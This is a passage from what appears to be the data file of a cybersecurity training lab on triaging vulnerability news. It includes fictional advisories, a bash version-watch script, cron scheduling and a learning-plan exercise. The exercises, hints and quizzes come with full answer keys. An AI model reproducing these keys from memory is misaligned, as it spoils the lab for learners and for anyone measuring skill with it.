Do you know somebody who runs it?`,no:"You have seen this name before. In lab 7, the test system of a client answered with `X-Powered-By: Quayside 2.1.4`.",why:"Northpier runs Quayside 2.1.4. Not your computer, but your client. Tell Helen today."},{id:"i3",src:"tools",at:"2026-11-12",title:"tidescan 3.0.0 is here",want:"week",body:"New output format, new names of options, twice as fast. Results of version 2 cannot be compared with those of version 3.",no:"It is no emergency, and it is not nothing either. New options and a new format: the whole team should change together, between two jobs.",why:"Plan it with the team, between two jobs."},{id:"i4",src:"week",at:"2026-11-15",title:"How a port in the north found its attackers after 200 days",want:"read",body:"A long report by the people who did it: which logs helped, which were missing, and what they would do differently today.",no:"It needs no action, but you can learn a lot from it. Take half an hour for it this weekend.",why:"Reports from real incidents are the best school."},{id:"i5",src:"cert",at:"2026-11-17",title:"Warning: hole in FormMill, a system for paper mills",want:"skip",body:"Severity 9.8 of 10. FormMill before version 7.2 lets strangers in without a password. There is an update.",no:"9.8 is a high number. But neither you nor one of your clients has this program. A number says how bad it is, not whether it concerns you.",why:"Very bad, and not yours. Next."},{id:"i6",src:"week",at:"2026-11-15",title:"New edition of the testing guide for websites",want:"read",body:"The free guide by volunteers has new chapters about interfaces and about sign-in with other accounts.",no:"It is no emergency, and it is one of the basic books of your job.",why:"Put it onto your reading list."},{id:"i7",src:"zero",at:"2026-11-18",title:"!!! ALL TERMINALS HACKED !!! tmux HOLE !!! SHARE NOW",want:"skip",body:"HUGE!!! Everybody who uses tmux is affected!!!!! No details yet. Stay tuned.",no:"No version, no source, no details. In the data you will see that it is about versions before 3.3, and you have 3.4.",why:"No source, no version. That is noise."},{id:"i8",src:"shop",at:"2026-11-18",title:"Seven reasons why your old firewall is a danger",want:"skip",body:"Reason 7 will surprise you: only the new WallMaster protects you completely.",no:"That is an advertisement.",why:"An advertisement."}]}},files:[{path:"/home/learner/feeds/inventory.txt",age:60,content:`tidescan 2.2.0
keel 1.4.2
sluice 5.2
tmux 3.4
logmoor 1.2.0
`},{path:"/home/learner/feeds/advisories.json",age:1,content:`[
 {
  "id": "HTSA-2026-07",
  "package": "tidescan",
  "summary": "A web server can write a file outside of the results folder",
  "introduced": "2.0.0",
  "fixed": "2.3.1",
  "severity": "high"
 },
 {
  "id": "HTSA-2026-06",
  "package": "keel",
  "summary": "Crash when a port list is empty",
  "introduced": "1.3.0",
  "fixed": "1.4.1",
  "severity": "low"
 },
 {
  "id": "HTSA-2026-05",
  "package": "mooring",
  "summary": "Names of servers are sent to a statistics page",
  "introduced": "0.1.0",
  "fixed": "0.9.2",
  "severity": "medium"
 },
 {
  "id": "HTSA-2026-04",
  "package": "sluice",
  "summary": "The history of the proxy can be read by other users of the computer",
  "introduced": "4.0",
  "fixed": "5.1",
  "severity": "medium"
 }
]
`},{path:"/home/learner/feeds/weaknesses.json",age:0,content:`[
 {
  "id": "DEMO-2026-0412",
  "product": "Quayside",
  "versions": "2.1.0 to 2.1.4",
  "cvss": 8.8,
  "epss": 0.71,
  "exploited": true,
  "due": "2026-11-30"
 },
 {
  "id": "DEMO-2026-0398",
  "product": "FormMill",
  "versions": "before 7.2",
  "cvss": 9.8,
  "epss": 0.03,
  "exploited": false,
  "due": null
 },
 {
  "id": "DEMO-2026-0377",
  "product": "tmux",
  "versions": "before 3.3",
  "cvss": 7.8,
  "epss": 0.01,
  "exploited": false,
  "due": null
 },
 {
  "id": "DEMO-2026-0355",
  "product": "BerthCam",
  "versions": "all",
  "cvss": 9.1,
  "epss": 0.88,
  "exploited": true,
  "due": "2026-11-10"
 },
 {
  "id": "DEMO-2026-0340",
  "product": "openssl",
  "versions": "3.0.0 to 3.0.13-3ubuntu3.5",
  "cvss": 5.9,
  "epss": 0.02,
  "exploited": false,
  "due": null
 }
]
`},{path:"/home/learner/feeds/releases.xml",age:1,content:`<?xml version="1.0"?>
<rss version="2.0">
<channel>
<title>Harbour Tools: releases</title>
<item><title>keel v1.5.0</title><pubDate>Mon, 16 Nov 2026 10:00:00 +0000</pubDate></item>
<item><title>tidescan 3.0.0</title><pubDate>Thu, 12 Nov 2026 09:00:00 +0000</pubDate></item>
<item><title>keel v1.4.2</title><pubDate>Wed, 30 Sep 2026 10:00:00 +0000</pubDate></item>
<item><title>tidescan 2.3.1</title><pubDate>Mon, 12 Oct 2026 09:00:00 +0000</pubDate></item>
<item><title>logmoor 1.2.0</title><pubDate>Fri, 03 Jul 2026 09:00:00 +0000</pubDate></item>
</channel>
</rss>
`},{path:"/home/learner/feeds/latest.txt",age:0,content:`keel 1.5.0
logmoor 1.2.0
sluice 5.2
tidescan 3.0.0
tmux 3.4
`},{path:"/home/learner/feeds/samples/have.txt",age:9,content:`crane 1.0
pilot 2.4
`},{path:"/home/learner/feeds/samples/same.txt",age:9,content:`pilot 2.4
`},{path:"/home/learner/feeds/samples/latest.txt",age:9,content:`crane 1.2
crane-extra 9.0
pilot 2.4
`},{path:"/home/learner/feeds/watch.sh",mode:"755",age:5,content:`#!/bin/bash
# watch.sh: is there a newer version of what I have?
# Use: watch.sh HAVE LATEST     both files: name, space, version
while read -r name have; do
  latest=$(grep "$name" "$2" | cut -d' ' -f2)
  echo "$name $have -> $latest"
done < "$1"
`}]},checks:[{id:"hours",title:"A colleague follows 14 sources, each with 20 articles a day. He needs one minute for each. How many hours is that in a week with 5 days? Round to a whole number",type:"answer_submitted",prompt:"Hours",accept:["23","23 hours","23.3","23.33"],see:{t:"What it costs",id:"s-what-it-costs"},near:[{k:"ans",v:"1400",html:"Those are minutes. Divide by 60."},{k:"ans",v:"4.7",html:"That is one day. The week has five."},{k:"ans",v:"5",html:"That is about one day. The week has five."}],hints:["Sources times articles times days gives the minutes.","14 x 20 x 5 = 1400 minutes. An hour has 60 of them.","1400 / 60 = 23.3, so about <strong>23</strong> hours."],learnHtml:"Every source looks harmless on its own. Together they eat the week. Work it out once, and choosing gets easier.",answer:{v:"23"},titleHtml:"A colleague follows 14 sources, each with 20 articles a day. He needs one minute for each. How many hours is that in a week with 5 days? Round to a whole number"},{id:"src",title:"**Lookout**, tab Sources: follow the four sources that are worth your time, and nobody else",type:"simulated_state",condition:"feed.sources == ok",see:{t:"What it costs",id:"s-what-it-costs"},near:[{k:"if",cond:"feed.src.raw == on",html:"More than 100 entries a day, unsorted. That is food for a program, not for you."},{k:"if",cond:"feed.src.zero == on",html:"60 alarms a day without sources. After a week you will not look at any alarm, also not at the real one."},{k:"if",cond:"feed.src.shop == on",html:"A firm that sells firewalls finds that you need a firewall. Every time."},{k:"if",cond:"feed.sources == no",html:"Four sources are worth it. Which one tells you about holes in your own tools?"}],hints:["Open <strong>Lookout</strong> and the tab Sources.","Leave out what shouts, what sells, and what comes a hundred times a day.","Follow the national cyber centre, Harbour Tools, the list of exploited weaknesses, and The Quay Weekly."],learnHtml:"Read how often each one comes, what it writes about, and who pays for it. The programs that you use every day should be among them.",answer:{steps:["Follow the national cyber centre, Harbour Tools, the list of exploited weaknesses, and The Quay Weekly."]},titleHtml:"<strong>Lookout</strong>, tab Sources: follow the four sources that are worth your time, and nobody else"},{id:"triage",title:"Now the articles of these four. Decide for each one: today, this week, worth reading, or not for you",detail:"`inventory.txt` says what you use, and `pipx list` too. One product you know from the test system of Northpier, in lab 7.",type:"simulated_state",condition:"feedok()",see:{t:"Does it concern me?",id:"s-does-it-concern-me"},near:[{k:"if",cond:"feed.i5 == now",html:"9.8 looks terrible. But who of you has a system for paper mills?"},{k:"if",cond:"feed.i2 == skip",html:"Not on your computer, right. But a client of yours has it."},{k:"if",cond:"feed.i1 == week",html:"The systems that you test can attack you through this hole. Do not wait."}],hints:["<code>cat ~/feeds/inventory.txt</code> shows what you have. In lab 7, the test system of Northpier told you its program: Quayside 2.1.4.","Open each article and choose. If a choice does not fit, a sentence tells you what you have missed.","Today: tidescan and Quayside. This week: tidescan 3.0.0. Worth reading: the port in the north, and the testing guide. Not for you: FormMill."],learnHtml:"Four questions: do I have it or a client, in this version, is it exploited, and how bad can it get? A high number alone says nothing about you.",answer:{cmds:["cat ~/feeds/inventory.txt"]},titleHtml:"Now the articles of these four. Decide for each one: today, this week, worth reading, or not for you",detailHtml:"<code>inventory.txt</code> says what you use, and <code>pipx list</code> too. One product you know from the test system of Northpier, in lab 7."},{id:"adv",title:"Do the same with data. `advisories.json` has four advisories of Harbour Tools. Which program of your `inventory.txt` is older than the repaired version?",type:"answer_submitted",prompt:"Program",accept:["tidescan"],see:{t:"Let the computer look",id:"s-let-the-computer-look"},near:[{k:"ans",v:"keel",html:"You have 1.4.2, and the hole was closed in 1.4.1. That one is fine."},{k:"ans",v:"sluice",html:"You have 5.2, and the hole was closed in 5.1. That one is fine."},{k:"ans",v:"mooring",html:"This one has a hole, but it is not in your inventory."}],hints:["<code>jq -r &#39;.[] | .package + &quot; &quot; + .fixed&#39; advisories.json</code> prints name and repaired version.","Compare with <code>cat inventory.txt</code>. keel 1.4.2 is newer than 1.4.1, and sluice 5.2 is newer than 5.1.","2.2.0 is older than 2.3.1, so it is <strong>tidescan</strong>."],learnHtml:"The same work with data: for each advisory, look if you have the program, and compare the versions. A version that is newer than the repaired one is fine.",answer:{v:"tidescan"},titleHtml:"Do the same with data. <code>advisories.json</code> has four advisories of Harbour Tools. Which program of your <code>inventory.txt</code> is older than the repaired version?"},{id:"update",title:"Close the hole on kestrel: bring it to version 2.3.1, pinned as before",type:"simulated_state",condition:"pipx(tidescan, 2.3.1) && pinnedpipx(tidescan)",see:{t:"Let the computer look",id:"s-let-the-computer-look"},near:[{k:"if",cond:"pipx(tidescan, 3.0.0)",html:"That is the new main version, with other options and another output. The team changes together, next week. Today: <code>==2.3.1</code>."},{k:"if",cond:"pipx(tidescan, 2.3.1) && !pinnedpipx(tidescan)",html:"The version is right, but it is not pinned. Name it: <code>pipx install --force tidescan==2.3.1</code>."},{k:"cmd",re:"^pipx upgrade",fl:"",html:"<code>pipx upgrade</code> jumps to the newest version, 3.0.0. Install the exact one: <code>pipx install --force tidescan==2.3.1</code>."},{k:"cmd",re:"^pipx install (?!.*--force)",fl:"",html:"It is installed already, so pipx does nothing. Add <code>--force</code>."}],hints:["The tool was installed with <code>pipx</code>, see lab 5. Version 3.0.0 is the newest, and it is not what you want today.","<code>pipx install --force</code> replaces what is there.","<code>pipx install --force tidescan==2.3.1</code>"],learnHtml:"A repair within the same main version changes little, so it can come at once. Write the exact version, so that the whole team has the same.",answer:{cmds:["pipx install --force tidescan==2.3.1"]},titleHtml:"Close the hole on kestrel: bring it to version 2.3.1, pinned as before"},{id:"kev",title:"`weaknesses.json` holds five holes. Two are exploited at this moment. Which **product** of these two does your client Northpier use?",type:"answer_submitted",prompt:"Product",accept:["Quayside","Quayside 2.1.4"],see:{t:"Three numbers",id:"s-three-numbers"},near:[{k:"ans",v:"BerthCam",html:"It is exploited, but Northpier does not have it, as far as you know. What did the header of their test system say?"},{k:"ans",v:"FormMill",html:"9.8, but <code>exploited</code> is false."}],hints:["<code>jq</code> can choose: <code>select(.exploited)</code> keeps only those with <code>true</code>.","<code>jq -r &#39;.[] | select(.exploited) | .product&#39; weaknesses.json</code>. Which of the two did you see at Northpier in lab 7?","The header <code>X-Powered-By</code> said <strong>Quayside</strong> 2.1.4."],learnHtml:"CVSS says how bad it would be, EPSS how likely, and <code>exploited</code> that it happens already. The last one weighs the most.",answer:{v:"Quayside"},titleHtml:"<code>weaknesses.json</code> holds five holes. Two are exploited at this moment. Which <strong>product</strong> of these two does your client Northpier use?"},{id:"rss",title:"`releases.xml` is the feed of Harbour Tools. Which version of `keel` is the newest in it?",type:"answer_submitted",prompt:"Version",accept:["v1.5.0","1.5.0","keel v1.5.0"],see:{t:"Let the computer look",id:"s-let-the-computer-look"},near:[{k:"ans",v:"v1.4.2",html:"That is the one that you have. There is a newer one."},{k:"ans",v:"3.0.0",html:"That is tidescan."}],hints:["<code>grep keel releases.xml</code> shows the lines.","<code>grep -oE &#39;keel v[0-9.]+&#39; releases.xml | sort -V</code>. The last one is the newest.","It is <strong>v1.5.0</strong>."],learnHtml:"An RSS feed is a text file with <code>&lt;item&gt;</code> parts. The order is not always the order of the versions, so let <code>sort -V</code> decide.",answer:{v:"v1.5.0"},titleHtml:"<code>releases.xml</code> is the feed of Harbour Tools. Which version of <code>keel</code> is the newest in it?"},{id:"watch",title:"`watch.sh` compares two lists, but it prints everything, and it mixes up names that begin in the same way. Repair it: only a line for each program with **another** version",detail:"Try it: `bash watch.sh samples/have.txt samples/latest.txt` should print only `crane 1.0 -> 1.2`.",type:"simulated_state",condition:"script.watch == ok",see:{t:"Comparing two lists",id:"s-comparing-two-lists"},near:[{k:"if",cond:"script.watch == found",html:"<code>bash watch.sh samples/have.txt samples/latest.txt</code> must print the line <code>crane 1.0 -&gt; 1.2</code>."},{k:"if",cond:"script.watch == same",html:"<code>pilot</code> has the same version in both lists, and is printed anyway. Print only what differs."},{k:"if",cond:"script.watch == name",html:"<code>crane-extra</code> is another program. Compare the whole name, not only a part."},{k:"if",cond:"script.watch == none",html:"With <code>samples/same.txt</code> there is nothing new, so there must be no output, not even an empty line."}],hints:["Compare the whole first column: <code>latest=$(awk -v n=&quot;$name&quot; &#39;$1 == n { print $2 }&#39; &quot;$2&quot;)</code>.","Print only if there is another version: <code>[ -n &quot;$latest&quot; ] &amp;&amp; [ &quot;$have&quot; != &quot;$latest&quot; ]</code>.","Edit <code>watch.sh</code> with <code>nano</code> or the Editor. The whole <code>if</code> stands in the lesson."],learnHtml:"Run it with the samples first. Two things are wrong: <code>crane</code> also finds <code>crane-extra</code>, and <code>pilot</code> is printed although nothing is new.",answer:{cmds:[`sed -i "s/latest=.*/latest=\\$(awk -v n=\\"\\$name\\" '\\$1 == n { print \\$2 }' \\"\\$2\\")/; s/^  echo \\(.*\\)/  if [ -n \\"\\$latest\\" ] \\&\\& [ \\"\\$have\\" != \\"\\$latest\\" ]; then echo \\1; fi/" watch.sh`,"bash watch.sh samples/have.txt samples/latest.txt"]},titleHtml:"<code>watch.sh</code> compares two lists, but it prints everything, and it mixes up names that begin in the same way. Repair it: only a line for each program with <strong>another</strong> version",detailHtml:"Try it: <code>bash watch.sh samples/have.txt samples/latest.txt</code> should print only <code>crane 1.0 -&gt; 1.2</code>."},{id:"cron",title:"Let it run every Monday at 08:30 with `inventory.txt` and `latest.txt`, and write the result into `news.txt`",type:"simulated_state",condition:"crontab(learner, /^30 0?8 \\* \\* (1|mon)\\s+.*watch\\.sh.*inventory\\.txt.*latest\\.txt.*news\\.txt/mi)",see:{t:"Comparing two lists",id:"s-comparing-two-lists"},near:[{k:"if",cond:"crontab(learner, /^8 30 /m)",html:"Minutes come first, then the hour: <code>30 8</code>."},{k:"if",cond:"crontab(learner, /^30 8 \\* \\* \\*/m)",html:"That is every day. The last field is the day of the week: 1 for Monday."},{k:"if",cond:"crontab(learner, /watch\\.sh/) && !crontab(learner, /news\\.txt/)",html:"Where does the result go? Add <code>&gt; news.txt</code>."},{k:"if",cond:"crontab(learner, /watch\\.sh/) && !crontab(learner, /inventory\\.txt.*latest\\.txt/)",html:"The script needs two files: first <code>inventory.txt</code>, then <code>latest.txt</code>."}],hints:["<code>crontab -e</code> opens the table. The fields: minute, hour, day, month, day of the week. Monday is 1.","The time is <code>30 8 * * 1</code>. Then <code>cd ~/feeds &amp;&amp;</code>, and the command.","<code>30 8 * * 1 cd ~/feeds &amp;&amp; bash watch.sh inventory.txt latest.txt &gt; news.txt</code>"],learnHtml:"What you have to start by hand, you forget by February. Cron starts in your home folder, so go to the right one first.",answer:{cmds:["(crontab -l 2>/dev/null; echo '30 8 * * 1 cd ~/feeds && bash watch.sh inventory.txt latest.txt > news.txt') | crontab -","crontab -l"]},titleHtml:"Let it run every Monday at 08:30 with <code>inventory.txt</code> and <code>latest.txt</code>, and write the result into <code>news.txt</code>"},{id:"carry",title:"After Foundations come the tracks. Open the **Track Map**, and look at `Detection Engineering`. How many modules of Foundations carry it?",type:"answer_submitted",prompt:"Number",accept:["6","six"],see:{t:"After Foundations",id:"s-after-foundations"},near:[{k:"ans",v:"5",html:"Count once more. Is another track still selected?"},{k:"ans",v:"9",html:"That is Web Application Security. Choose Detection Engineering."}],hints:["Open the <strong>Track Map</strong> and click on Detection Engineering.","Count the lines below &quot;These modules of Foundations carry it&quot;.","Linux administration, Windows, packet analysis, frameworks, working with text, and security operations: <strong>6</strong>."],learnHtml:"Each track stands on certain modules. If one of them is shaky, go back to it first. That is quicker than getting stuck in the track.",answer:{v:"6"},titleHtml:"After Foundations come the tracks. Open the <strong>Track Map</strong>, and look at <code>Detection Engineering</code>. How many modules of Foundations carry it?"},{id:"plan",title:"Choose the track that **you** want, and make a plan for the first month that holds",type:"simulated_state",condition:"path.saved == ok && exists(/home/learner/learning-plan.md)",see:{t:"A plan that holds",id:"s-a-plan-that-holds"},near:[{k:"if",cond:"path.saved == no",html:"The window says below the button what is missing."}],hints:["Choose a track, the hours in a week, three steps, and a day to look back.","At least one step should be something that you do, and one something that you can show.","For example 4 hours, &quot;Finish the first five labs of the track&quot;, &quot;Build a target in the own lab and attack it&quot;, &quot;Write one page about something that I understood&quot;, and Friday. Then &quot;Save my plan&quot;."],learnHtml:"There is no right track. There are only plans that hold, and plans that are too big. The window tells you what it does not believe.",answer:{steps:["For example 4 hours, &quot;Finish the first five labs of the track&quot;, &quot;Build a target in the own lab and attack it&quot;, &quot;Write one page about something that I understood&quot;, and Friday.","Then &quot;Save my plan&quot;."]},titleHtml:"Choose the track that <strong>you</strong> want, and make a plan for the first month that holds"},{id:"diary",title:"Start a diary of learning, `~/learning-log.md`: the date of today, one thing that you have understood, and one **question** that is still open",type:"simulated_state",condition:"has(/home/learner/learning-log.md, /2026-11-18[\\s\\S]*\\w{3,}[\\s\\S]*\\?/)",see:{t:"A plan that holds",id:"s-a-plan-that-holds"},near:[{k:"if",cond:"has(/home/learner/learning-log.md, /2026-11-18/) && !has(/home/learner/learning-log.md, /\\?/)",html:"What do you not understand yet? Write it down as a question, with a question mark."},{k:"if",cond:"exists(/home/learner/learning-log.md) && !has(/home/learner/learning-log.md, /2026-11-18/)",html:"The date is missing: 2026-11-18."}],hints:["The file is <code>~/learning-log.md</code>. The date of today is 2026-11-18.","A question ends with a question mark.","<code>printf &#39;## 2026-11-18\\nUnderstood: a high CVSS is not my problem if I do not have the product.\\nOpen: how is EPSS calculated?\\n&#39; &gt; ~/learning-log.md</code>"],learnHtml:"Three lines are enough. The open question is the best of them, because it tells you where to go on.",answer:{cmds:["printf '## 2026-11-18\\nUnderstood: a high CVSS is not my problem if I do not have the product.\\nOpen: how is EPSS calculated?\\n' > ~/learning-log.md"]},titleHtml:"Start a diary of learning, <code>~/learning-log.md</code>: the date of today, one thing that you have understood, and one <strong>question</strong> that is still open"}],flags:[],quiz:[{id:"q1",prompt:"A hole has a severity of 9.8. What do you ask first?",options:["Do I or my clients use this product, in this version?","Is there a video about it?","Who has found it?"],correct:0,explanation:"A 9.8 in a program that nobody of you has is less urgent than a 7 in the tool that you start every day.",promptHtml:"A hole has a severity of 9.8. What do you ask first?",optionsHtml:["Do I or my clients use this product, in this version?","Is there a video about it?","Who has found it?"],explHtml:"A 9.8 in a program that nobody of you has is less urgent than a 7 in the tool that you start every day."},{id:"q2",prompt:"What is special about a list of exploited weaknesses, like the KEV catalogue of CISA?",options:["It names only holes that are really used in attacks","It is only for authorities in the United States","It holds all holes with a severity above 9, for all products","It guesses what will be attacked next year"],correct:0,explanation:"Only a small part of all known holes is ever used. The list says what happens now. EPSS is the one that guesses: how likely is an attack within the next 30 days?",promptHtml:"What is special about a list of exploited weaknesses, like the KEV catalogue of CISA?",optionsHtml:["It names only holes that are really used in attacks","It is only for authorities in the United States","It holds all holes with a severity above 9, for all products","It guesses what will be attacked next year"],explHtml:"Only a small part of all known holes is ever used. The list says what happens now. EPSS is the one that guesses: how likely is an attack within the next 30 days?"},{id:"q3",prompt:"Why must a tester keep his own tools up to date?",options:["Because clients like new version numbers","The systems under test send data to them, and may attack them","Because old tools find more, and a report with fewer findings is shorter"],correct:1,explanation:"A scanner reads what a stranger's server sends. If the scanner has a hole, the server can attack the tester.",promptHtml:"Why must a tester keep his own tools up to date?",optionsHtml:["Because clients like new version numbers","The systems under test send data to them, and may attack them","Because old tools find more, and a report with fewer findings is shorter"],explHtml:"A scanner reads what a stranger&#39;s server sends. If the scanner has a hole, the server can attack the tester."},{id:"q4",prompt:"Which sentence is a good step in a learning plan?",options:["Get better at security","Learn everything about networks by Friday, with four books and all videos that I can find","By Friday, build a target with one weak password, find it, and write half a page about it"],correct:2,explanation:"It has a date, something to do with your hands, and a result that you can show.",promptHtml:"Which sentence is a good step in a learning plan?",optionsHtml:["Get better at security","Learn everything about networks by Friday, with four books and all videos that I can find","By Friday, build a target with one weak password, find it, and write half a page about it"],explHtml:"It has a date, something to do with your hands, and a result that you can show."},{id:"q5",prompt:"What helps most to remember something for a long time?",options:["Marking the text in three colours","Reading the same chapter five times on one evening","Doing it again without help, some days later"],correct:2,explanation:"Fetching it out of your memory makes it stay, and the pause makes it harder and better. That is why there are quizzes at the end of each lab.",promptHtml:"What helps most to remember something for a long time?",optionsHtml:["Marking the text in three colours","Reading the same chapter five times on one evening","Doing it again without help, some days later"],explHtml:"Fetching it out of your memory makes it stay, and the pause makes it harder and better. That is why there are quizzes at the end of each lab."}],groups:[{title:"Few and good sources",checks:["hours","src","triage"]},{title:"Let the computer look",checks:["adv","update","kev","rss","watch","cron"]},{title:"Your way",checks:["carry","plan","diary"]}],walk:`<ol>
<li>Calculate: 14 x 20 x 5 minutes, in hours.</li>
<li>Lookout, Sources: the four that name versions, come rarely, and do not sell anything.</li>
<li>Lookout, Articles: compare each with <code>inventory.txt</code> and your clients.</li>
<li><code>advisories.json</code> and <code>inventory.txt</code> next to each other.</li>
<li><code>pipx install --force tidescan==2.3.1</code>.</li>
<li><code>weaknesses.json</code>: select what is exploited.</li>
<li><code>releases.xml</code>: <code>sort -V</code>.</li>
<li><code>watch.sh</code>: compare the whole name, and print only differences.</li>
<li><code>crontab -e</code>.</li>
<li>Track Map: Detection Engineering.</li>
<li>Your own track, hours, three steps, a day.</li>
<li><code>~/learning-log.md</code>.</li>
</ol>
`,lessonHtml:`<p>More than a hundred new weaknesses are published on a normal day. Nobody reads that, and nobody has to. People who seem to know everything have done two things: they have chosen few sources, and they know exactly what they own. Then most of the news answers itself.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to choose sources, and how to leave the others</li>
<li>How to decide in a minute whether a warning concerns you</li>
<li>How a small script watches your tools</li>
<li>How to make a learning plan for the time after Foundations</li>
</ul>
<h2 id="s-what-it-costs">What it costs</h2>
<p>Count before you subscribe. 14 sources, 20 articles a day each, one minute for each article, five days:</p>
<pre><code class="language-bash">echo $((14 * 20 * 5 / 60))      # hours in a week
</code></pre>
<p>That is more than half of a job. So somebody who follows everything reads nothing. A good source has these signs:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Good</th>
<th>Leave it</th>
</tr>
</thead>
<tbody><tr>
<td>names versions, and says what to do</td>
<td>only says that it is terrible</td>
</tr>
<tr>
<td>links to the original</td>
<td>&quot;experts say&quot;</td>
</tr>
<tr>
<td>corrects its own mistakes openly</td>
<td>deletes them quietly</td>
</tr>
<tr>
<td>lives from its readers or from a public budget</td>
<td>ends each article with its own product</td>
</tr>
<tr>
<td>comes rarely</td>
<td>comes every hour</td>
</tr>
</tbody></table></div>
<p>A mix that works for many people: <strong>one</strong> official warning service of your country, the <strong>makers</strong> of your own tools, a list of holes that are <strong>really exploited</strong>, and <strong>one</strong> editor who sorts the rest for you.</p>
<p>Once in three months, go through the list. What did you not open for a month? Away with it.</p>
<h2 id="s-does-it-concern-me">Does it concern me?</h2>
<p>Module 23 explains how a company deals with weaknesses. For your own toolkit, a small version is enough. Four questions, in this order:</p>
<ol>
<li>Do I have it, or does one of my clients?</li>
<li>In this version?</li>
<li>Is it exploited at the moment?</li>
<li>What can happen in the worst case?</li>
</ol>
<div class="md-t"><table>
<thead>
<tr>
<th>Answer</th>
<th>What you do</th>
</tr>
</thead>
<tbody><tr>
<td>mine, my version, and dangerous</td>
<td>act today</td>
</tr>
<tr>
<td>mine, but no hurry</td>
<td>plan it for this week</td>
</tr>
<tr>
<td>not mine, but I can learn from it</td>
<td>put it on the reading list</td>
</tr>
<tr>
<td>anything else</td>
<td>next</td>
</tr>
</tbody></table></div>
<p>For the first question you need a list of what you have: the <strong>inventory</strong> from lab 1. Without it, every warning costs half an hour.</p>
<p>Your tools are special in one way: they read what strangers send. A scanner that has a hole can be attacked <strong>by the server that it scans</strong>. So a warning about your own scanner comes before one with a higher number about something else.</p>
<p>And if a client has it, tell your lead, and not the whole world. The lead decides who calls.</p>
<h3 id="s-three-numbers">Three numbers</h3>
<div class="md-t"><table>
<thead>
<tr>
<th>Name</th>
<th>Question</th>
<th>Made by</th>
</tr>
</thead>
<tbody><tr>
<td><strong>CVSS</strong>, 0 to 10</td>
<td>How bad would it be?</td>
<td>the maker, or a database</td>
</tr>
<tr>
<td><strong>EPSS</strong>, 0 to 1</td>
<td>How likely is an attack within the next 30 days?</td>
<td>FIRST, calculated anew each day</td>
</tr>
<tr>
<td><strong>KEV</strong></td>
<td>Is it being exploited already?</td>
<td>CISA, a list with dates</td>
</tr>
</tbody></table></div>
<p>A 9.8 with an EPSS of 0.03 in a program that you do not have is no reason to get up at night.</p>
<h2 id="s-let-the-computer-look">Let the computer look</h2>
<p>Many makers publish their warnings as data. Then a program can ask the first two questions for you:</p>
<pre><code class="language-bash">jq -r &#39;.[] | &quot;\\(.package) repaired in \\(.fixed)&quot;&#39; advisories.json
jq -r &#39;.[] | select(.exploited) | .product&#39; weaknesses.json
</code></pre>
<p>New versions often come as <strong>RSS</strong> or <strong>Atom</strong>, a list in XML that has been there for 25 years and still works everywhere. Most pages with releases have one, often with <code>.atom</code> or <code>/feed</code> at the end of the address. It needs no account, and nobody measures what you read.</p>
<pre><code class="language-bash">grep -oE &#39;keel v[0-9.]+&#39; releases.xml | sort -V | tail -1
</code></pre>
<p><code>sort -V</code> sorts versions as people do: 1.10 comes after 1.9. The newest entry does not always stand at the top, because old versions get repairs as well.</p>
<h3 id="s-comparing-two-lists">Comparing two lists</h3>
<p><code>watch.sh</code> reads what you have, and looks for each name in the list of the newest versions. Two mistakes are common:</p>
<ul>
<li><code>grep crane</code> also finds <code>crane-extra</code>. Compare the whole word in the first column: <code>awk -v n=&quot;$name&quot; &#39;$1 == n { print $2 }&#39; FILE</code>.</li>
<li>It prints everything. A message that comes every week and says &quot;nothing new&quot; is not read after a month. <strong>Silence means: all is well.</strong></li>
</ul>
<pre><code class="language-bash">if [ -n &quot;$latest&quot; ] &amp;&amp; [ &quot;$have&quot; != &quot;$latest&quot; ]; then
  echo &quot;$name $have -&gt; $latest&quot;
fi
</code></pre>
<p>With <code>cron</code> (module 03), it runs by itself:</p>
<pre><code class="language-text">30 8 * * 1  cd ~/feeds &amp;&amp; bash watch.sh inventory.txt latest.txt &gt; news.txt
</code></pre>
<p>The script tells you, and you decide. A new main version, like 3.0.0 after 2.3.1, may change options and results. Never let it come in on its own in the middle of a job. A repair, like 2.3.1 after 2.2.0, should come fast.</p>
<h2 id="s-after-foundations">After Foundations</h2>
<p>Foundations is the trunk. The specialist tracks are branches, and they fall into five groups:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Group</th>
<th>Tracks, for example</th>
<th>You like it if</th>
</tr>
</thead>
<tbody><tr>
<td>Attack, with permission</td>
<td>web, API, network, Active Directory, red teaming</td>
<td>you want to know how it breaks</td>
</tr>
<tr>
<td>Find and answer attacks</td>
<td>detection, DFIR, malware, threat intelligence, OSINT</td>
<td>you like riddles and patience</td>
</tr>
<tr>
<td>Attack and harden platforms</td>
<td>cloud, containers, AI</td>
<td>you like it when things run, and want to know why they fall</td>
</tr>
<tr>
<td>Look inside</td>
<td>reverse engineering, binaries, firmware, Android, iOS, IoT, wireless</td>
<td>you take clocks apart</td>
</tr>
<tr>
<td>Practise with real tools and cases</td>
<td>security tools, real-world CVEs, field simulator</td>
<td>you learn best with your hands on it</td>
</tr>
</tbody></table></div>
<p>They need each other. Who writes rules against attacks must know attacks. Who attacks websites reads the same HTTP as somebody who defends them. Choose <strong>one</strong> for the next months. The choice is not for life, and nothing that you learn there is lost.</p>
<h2 id="s-a-plan-that-holds">A plan that holds</h2>
<p>Most plans die in the second week, because they are too big. This helps:</p>
<ul>
<li><strong>Few hours, but every week.</strong> Two times two hours beat one weekend a month.</li>
<li><strong>Do, do not only read.</strong> At least one step in which your hands work, in your own lab.</li>
<li><strong>Show something.</strong> One page, one small tool, one note for a colleague. What you can explain, you have understood.</li>
<li><strong>Repeat after some days</strong>, without help. That feels harder than reading it again, and that is why it works.</li>
<li><strong>Look back</strong> on a fixed day: what worked, what do I leave out?</li>
</ul>
<p>A <strong>diary of learning</strong> needs three lines: date, what I have understood, what I still do not understand. The open questions are the most valuable part, because they are your next plan.</p>
<p>And practise only on what is yours, or where somebody has allowed it in writing. That does not change in any track.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.cisa.gov/known-exploited-vulnerabilities-catalog" target="_blank" rel="noopener noreferrer">CISA: Known Exploited Vulnerabilities Catalog</a></li>
<li><a href="https://www.first.org/epss/" target="_blank" rel="noopener noreferrer">FIRST: Exploit Prediction Scoring System</a></li>
<li><a href="https://csrc.nist.gov/pubs/sp/800/40/r4/final" target="_blank" rel="noopener noreferrer">NIST SP 800-40 Rev. 4, Guide to Enterprise Patch Management Planning</a></li>
